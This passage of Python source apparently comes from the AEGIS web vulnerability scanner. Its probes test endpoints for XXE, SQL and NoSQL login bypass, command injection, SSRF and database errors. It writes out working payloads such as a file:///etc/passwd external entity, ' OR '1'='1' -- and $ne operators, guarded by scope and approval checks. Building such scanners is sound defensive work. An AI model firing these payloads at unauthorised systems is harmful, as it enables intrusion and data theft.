                                               impact="Attackers can make your server call internal services and cloud metadata addresses.", remediation="Allow-list destinations, refuse private/loopback ranges after resolving, disable redirects."))
                    finally:
                        lst2.close()
            except ScopeError:
                continue
            except Exception:
                continue
    return out, n


async def run_posts(aud, client, res, label="anonymous", cap=14) -> tuple[list[Finding], int]:
    """POST endpoints given by the operator (API description) or found as forms: XML body (entity processing / XXE) and JSON body (quote -> database error,
    echo arithmetic). POST changes state, so only with approved write tests. Nothing is stored or executed beyond the harmless markers."""
    out: list[Finding] = []
    cfg = getattr(aud, "auth_cfg", None)
    if not (cfg and getattr(cfg, "write_approved", False)):
        return out, 0
    aud.g.require_profile("advanced")
    n = 0
    seen = set()
    tgt = [(u, []) for u in sorted(getattr(res, "post_endpoints", ()))]
    tgt += [(f["action_url"], [x["name"] for x in f["inputs"] if x["name"] and x["type"] in ("text", "search", "textarea", "input", "")]) for f in res.forms if f["method"] == "post" and f.get("id") == "seed"]
    for url, fields in tgt:
        key = url.split("?")[0]
        if key in seen or n >= cap:
            continue
        seen.add(key)
        n += 1
        try:
            tag = "AEGIS" + secrets.token_hex(3)
            ent = f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x "{tag}">]><r><a>&x;</a><name>&x;</name></r>'
            r = await aud.get(key, method="POST", client=client, content=ent, headers={"Content-Type": "application/xml"})
            if r is not None and tag in r.text[:300_000] and f"&x;" not in r.text[:300_000]:
                ev = f"An XML body with a harmless internal entity was accepted and the entity was expanded in the answer ({label} session)."
                conf, ver = "medium", LIKELY
                rf = await aud.get(key, method="POST", client=client, content='<?xml version="1.0"?><!DOCTYPE r [<!ENTITY y SYSTEM "file:///etc/passwd">]><r><a>&y;</a><name>&y;</name></r>', headers={"Content-Type": "application/xml"})
                if rf is not None and PASSWD.search(rf.text[:300_000]):
                    ev += " A second request with an external file entity made the page return a world-readable system file (only the fact is stored)."
                    conf, ver = "high", CONF
                out.append(Finding(title="The XML parser expands entities from the request (XXE)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                   url=key, rule_id=f"probe:xxe:{urlparse(key).path}", confidence=conf, verification=ver, cwe=["CWE-611"], evidence=ev,
                                   impact="Attackers can make the server read local files, call internal addresses or exhaust memory (entity expansion).",
                                   remediation="Disable DTDs and external entities in the XML parser (e.g. defusedxml in Python, FEATURE_SECURE_PROCESSING in Java), or switch to JSON."))
            # multipart XML upload: fields come from the endpoint's own GET page (a file input), never guessed
            try:
                pg = await aud.get(key, client=client)
                if pg is not None and "html" in pg.headers.get("content-type", ""):
                    for f2 in crawler.parse_html(pg.text[:300_000]).forms:
                        for fi in [x for x in f2["inputs"] if x["type"] == "file" and x["name"]]:
                            t3 = "AEGIS" + secrets.token_hex(3)
                            doc = f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x "{t3}">]><r><a>&x;</a><name>&x;</name></r>'
                            r = None
                            for nm in dict.fromkeys([fi["name"], fi["name"].rstrip("/")]):      # unquoted name=doc/> is read as "doc/" by HTML rules; try the clean name too
                                r = await aud.get(key, method="POST", client=client, files={nm: ("a.xml", doc.encode(), "application/xml")})
                                if r is not None and t3 in r.text[:300_000]:
                                    break
                            if r is not None and t3 in r.text[:300_000] and "&x;" not in r.text[:300_000]:
                                out.append(Finding(title="The XML parser expands entities from an uploaded file (XXE)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                                   url=key, rule_id=f"probe:xxe:{urlparse(key).path}", confidence="medium", verification=LIKELY, cwe=["CWE-611"],
                                                   evidence=f"An uploaded XML file with a harmless internal entity was parsed and the entity expanded in the answer ({label} session).",
                                                   impact="Attackers can make the server read local files, call internal addresses or exhaust memory.",
                                                   remediation="Disable DTDs and external entities in the XML parser (defusedxml / FEATURE_SECURE_PROCESSING)."))
            except ScopeError:
                raise
            except Exception:
                pass
            # login bypass: a wrong-password baseline versus injection payloads (SQL quote logic and NoSQL operators), only on endpoints that look like a sign-in
            if re.search(r"(?i)login|signin|auth|session", key):
                uk = next((f for f in fields if re.search(r"(?i)user|name|email|login", f)), None)
                pk = next((f for f in fields if re.search(r"(?i)pass|pwd", f)), None) or ("password" if uk else None)
                if uk and pk:
                    async def attempt(u, pw, js):
                        kw = {"json": {uk: u, pk: pw}} if js else {"data": {uk: u, pk: pw}}
                        aud.g.check_url(key)
                        await aud.g.throttle()
                        try:
                            return await client.post(key, follow_redirects=False, **kw)      # no redirect following: the redirect itself is the evidence
                        except Exception:
                            return None
                    for js in (False, True):
                        b = await attempt("aegis-nobody", "aegis-wrong", js)
                        if b is None:
                            continue
                        cands = [("' OR '1'='1' -- ", "x", "an always-true SQL condition"), ("admin' -- ", "x", "a SQL comment that drops the password check")]
                        if js:
                            cands += [({"$ne": None}, {"$ne": None}, "NoSQL 'not equal' operators instead of text")]
                        for u, pw, why in cands:
                            r = await attempt(u, pw, js)
                            if r is None:
                                continue
                            loc = r.headers.get("location", "")
                            ok_status = r.status_code < 400 and b.status_code >= 400
                            ok_redirect = r.is_redirect and (not b.is_redirect or loc != b.headers.get("location", "")) and not re.search(r"(?i)login|signin|error", loc)
                            ok_cookie = bool(r.headers.get("set-cookie")) and not b.headers.get("set-cookie") and r.status_code < 400
                            if ok_status or ok_redirect or ok_cookie:
                                nosql = isinstance(u, dict)
                                out.append(Finding(title="Sign-in can be bypassed with an injection payload" + (" (NoSQL operators)" if nosql else " (SQL)"), category="injection", severity="critical", asset=aud.host, source="aegis-probe",
                                                   url=key, rule_id=f"probe:{'nosqli' if nosql else 'sqli-login'}:{urlparse(key).path}", confidence="high", verification=CONF, cwe=["CWE-943" if nosql else "CWE-89"],
                                                   evidence=f"A wrong password gave HTTP {b.status_code}; a request with {why} gave HTTP {r.status_code}{' to ' + loc if loc else ''}. No real account name or password was used.",
                                                   impact="Anyone can sign in as any user, including administrators, without a password.",
                                                   remediation="Use parameterised queries and compare password hashes in code; reject non-string credentials (type-check JSON) and never pass request objects straight into a database query."))
                                break
            # entity declarations accepted while an undefined entity is refused = the parser processes DTDs (covers answers that never echo the parsed text, e.g. entity-expansion DoS apps)
            try:
                tg = "AEGIS" + secrets.token_hex(3)
                good = await aud.get(key, method="POST", client=client, content=f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x "{tg}">]><r>&x;</r>', headers={"Content-Type": "application/xml"})
                bad = await aud.get(key, method="POST", client=client, content='<?xml version="1.0"?><r>&aegisundefined;</r>', headers={"Content-Type": "application/xml"})
                plain = await aud.get(key, method="POST", client=client, content='<?xml version="1.0"?><r>1</r>', headers={"Content-Type": "application/xml"})
                if good is not None and bad is not None and plain is not None and plain.status_code < 400 and good.status_code < 400 and bad.status_code >= 400 \
                        and not any(f.rule_id == f"probe:xxe:{urlparse(key).path}" for f in out):
                    out.append(Finding(title="The XML parser accepts entity declarations from the request (entity expansion / XXE risk)", category="injection", severity="medium", asset=aud.host, source="aegis-probe",
                                       url=key, rule_id=f"probe:xxe:{urlparse(key).path}", confidence="medium", verification=LIKELY, cwe=["CWE-611", "CWE-776"],
                                       evidence=f"A plain XML body gave HTTP {plain.status_code}; a body declaring a harmless internal entity gave {good.status_code}; a body using an undefined entity gave {bad.status_code}. The parser therefore reads the DOCTYPE section. No file or address was requested and no large expansion was sent.",
                                       impact="If the parser also resolves external entities or recursive entities, attackers can read server files, reach internal addresses or exhaust memory.",
                                       remediation="Disable DTDs and external entities (defusedxml in Python, FEATURE_SECURE_PROCESSING / disallow-doctype-decl in Java, libxml_disable_entity_loader in PHP), and cap request size."))
            except ScopeError:
                raise
            except Exception:
                pass
            # blind (out-of-band) XXE: an external entity pointing at AEGIS's own listener; only a request received there counts
            if aud.host in ("127.0.0.1", "localhost", "::1"):
                lst = _Listener()
                try:
                    tok = "aegis-" + secrets.token_hex(4)
                    for addr in lst.addresses():
                        d = f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY z SYSTEM "http://{addr}:{lst.port}/{tok}">]><r><a>&z;</a><name>&z;</name></r>'
                        await aud.get(key, method="POST", client=client, content=d, headers={"Content-Type": "application/xml"})
                        if any(tok in h for h in lst.hits):
                            break
                    if any(tok in h for h in lst.hits):
                        out.append(Finding(title="The XML parser fetches external entities from the request (blind XXE / SSRF)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                           url=key, rule_id=f"probe:xxe:oob:{urlparse(key).path}", confidence="high", verification=CONF, cwe=["CWE-611", "CWE-918"],
                                           evidence="AEGIS' own listener received a request caused by an external entity in the XML body (token matched), even if the page shows nothing.",
                                           impact="Attackers can read local files, call internal services and exfiltrate data out-of-band.",
                                           remediation="Disable DTDs and external entities in the XML parser (defusedxml / FEATURE_SECURE_PROCESSING)."))
                finally:
                    lst.close()
            for fld in fields:
                async def sj(v):
                    return await aud.get(key, method="POST", client=client, json={f: (v if f == fld else "1") for f in fields})
                b = await sj("1")
                r = await sj("1'")
                if r is not None and SQL_ERR.search(r.text[:300_000]) and not (b is not None and SQL_ERR.search(b.text[:300_000])):
                    out.append(Finding(title=f"JSON field '{fld}' triggers a database error (possible SQL injection)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                       url=key, rule_id=f"probe:sqli:{urlparse(key).path}:{fld}", confidence="medium", verification=LIKELY, cwe=["CWE-89"],
                                       evidence=f"A single quote in the JSON field '{fld}' ({label} session) made the page print a database error.", impact="An attacker may read or change the database.",
                                       remediation="Use parameterised queries / prepared statements; hide database errors from users."))
                if URL_PARAM.search(fld) and aud.host in ("127.0.0.1", "localhost", "::1"):
                    lst2 = _Listener()
                    try:
                        tok = "aegis-" + secrets.token_hex(4)
                        for addr in lst2.addresses():
                            await sj(f"http://{addr}:{lst2.port}/{tok}")
                            if any(tok in h for h in lst2.hits):
                                break
                        if any(tok in h for h in lst2.hits):
                            out.append(Finding(title=f"JSON field '{fld}' makes the server fetch any address (SSRF)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                               url=key, rule_id=f"ssrf:probe:{urlparse(key).path}:{fld}", confidence="high", verification=CONF, cwe=["CWE-918"],
                                               evidence=f"AEGIS' own listener received a request caused by the JSON field '{fld}' ({label} session; token matched).",
                                               impact="Attackers can make your server call internal services and cloud metadata addresses.", remediation="Allow-list destinations, refuse private/loopback ranges after resolving, disable redirects."))
                    finally:
                        lst2.close()
                t2 = "AEGIS" + secrets.token_hex(2)
                for sep in (";", "|", "&&"):
                    r = await sj(f"1{sep}echo {t2}$((6*7))")
                    if r is not None and f"{t2}42" in r.text[:300_000]:
                        out.append(Finding(title=f"JSON field '{fld}' runs operating-system commands (command injection)", category="injection", severity="critical", asset=aud.host, source="aegis-probe",
                                           url=key, rule_id=f"probe:cmdi:{urlparse(key).path}:{fld}", confidence="high", verification=CONF, cwe=["CWE-78"],
                                           evidence=f"Sending '{sep}echo <marker>$((6*7))' in the JSON field '{fld}' made the page print the marker followed by 42.",
                                           impact="An attacker can run any command on the server.", remediation="Never pass request values to a shell; use library functions or an argument list and a strict allow-list."))
                        break
        except ScopeError:
            continue
        except Exception:
            continue
    return out, n


async def path_probes(aud, client, res, label="anonymous", cap=15) -> list[Finding]:
    """Path parameters from a public API description (/users/v1/{name}): a stray quote that makes the API print a database error."""
    out = []
    for tpl in sorted(t for t in getattr(res, "path_templates", ()) if t.count("{}") == 1)[:cap]:
        try:
            base = await aud.get(tpl.replace("{}", "aegis" + secrets.token_hex(2)), client=client)
            r = await aud.get(tpl.replace("{}", "aegis'"), client=client)
            if r is not None and SQL_ERR.search(r.text[:300_000]) and not (base is not None and SQL_ERR.search(base.text[:300_000])):
                path = urlparse(tpl).path
                out.append(Finding(title=f"Path parameter in {path} triggers a database error (possible SQL injection)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                   url=tpl.replace("{}", "x"), rule_id=f"probe:sqli:{path}:path", confidence="medium", verification=LIKELY, cwe=["CWE-89"],
                                   evidence=f"A single quote in the URL path segment made the API print a database error ({label} session). A normal value did not.",
                                   impact="An attacker may read or change the database.", remediation="Use parameterised queries / prepared statements; never build SQL from path or query values; hide database errors."))
        except ScopeError:
            continue
        except Exception:
            continue
    return out


async def header_probes(aud, client, res, label="anonymous") -> list[Finding]:
    """Operator-supplied request-header inputs (X-... names given in the API description): a stray quote that makes the page print a database error."""
    out: list[Finding] = []
    for url, names in getattr(res, "header_seeds", {}).items():
        for nm in names:
            try:
                base = await aud.get(url, client=client, headers={nm: "1"})
                r = await aud.get(url, client=client, headers={nm: "1'"})
                if r is not None and SQL_ERR.search(r.text[:300_000]) and not (base is not None and SQL_ERR.search(base.text[:300_000])):
                    out.append(Finding(title=f"Request header '{nm}' triggers a database error (possible SQL injection)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                       url=url, rule_id=f"probe:sqli:{urlparse(url).path}:{nm}", confidence="medium", verification=LIKELY, cwe=["CWE-89"],
                                       evidence=f"A single quote in the header '{nm}' ({label} session) made the page print a database error.", impact="An attacker may read or change the database.",
                                       remediation="Treat headers as untrusted input: parameterised queries everywhere, hide database errors."))
            except ScopeError:
                continue
            except Exception:
                continue
    return out
